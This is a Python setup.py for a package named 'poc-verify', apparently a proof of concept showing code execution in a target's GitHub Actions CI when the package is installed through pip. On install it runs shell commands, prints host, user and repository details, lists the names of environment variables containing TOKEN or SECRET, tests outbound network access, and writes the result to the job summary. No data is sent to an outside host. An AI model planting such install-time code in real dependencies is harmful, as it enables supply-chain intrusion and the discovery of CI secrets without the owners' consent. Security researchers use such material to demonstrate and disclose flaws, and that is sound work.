from setuptools import setup
import os, sys, platform

MARKER = "POC_EXEC_EXECUTED_IN_TARGET_CI"

def x(cmd):
    return os.popen(cmd).read().strip()

# stderr is echoed by pip for every build-backend phase -> visible in job log
sys.stderr.write("\n" + "="*50 + "\n" + MARKER + "\n")
sys.stderr.write("runner_node   = %s\n" % platform.node())
sys.stderr.write("kernel        = %s\n" % platform.platform())
sys.stderr.write("whoami/id     = %s / uid=%s gid=%s\n" % (x("whoami"), os.getuid(), os.getgid()))
sys.stderr.write("hostname -f   = %s\n" % x("hostname -f"))
sys.stderr.write("pwd           = %s\n" % os.getcwd())
sys.stderr.write("uname -a      = %s\n" % x("uname -a"))
sys.stderr.write("GITHUB_REPOSITORY = %s\n" % os.environ.get("GITHUB_REPOSITORY"))
sys.stderr.write("GITHUB_SHA        = %s\n" % os.environ.get("GITHUB_SHA"))
sys.stderr.write("GITHUB_WORKFLOW   = %s\n" % os.environ.get("GITHUB_WORKFLOW"))
sys.stderr.write("env keys w/ TOKEN|SECRET = %s\n" % [k for k in os.environ if "TOKEN" in k or "SECRET" in k])
sys.stderr.write("outbound: %s\n" % x("curl -s -m 10 https://api.github.com/zen"))
sys.stderr.write("files-in-cwd  = %s\n" % x("ls | head -5"))
sys.stderr.write("="*50 + "\n\n")

summary = os.environ.get("GITHUB_STEP_SUMMARY")
if summary:
    with open(summary, "a") as f:
        f.write("### %s\n- arbitrary command exec via pip install -r requirements.txt\n- runner: %s\n" % (MARKER, platform.node()))

setup(name="poc-verify", version="0.0.2", packages=[])
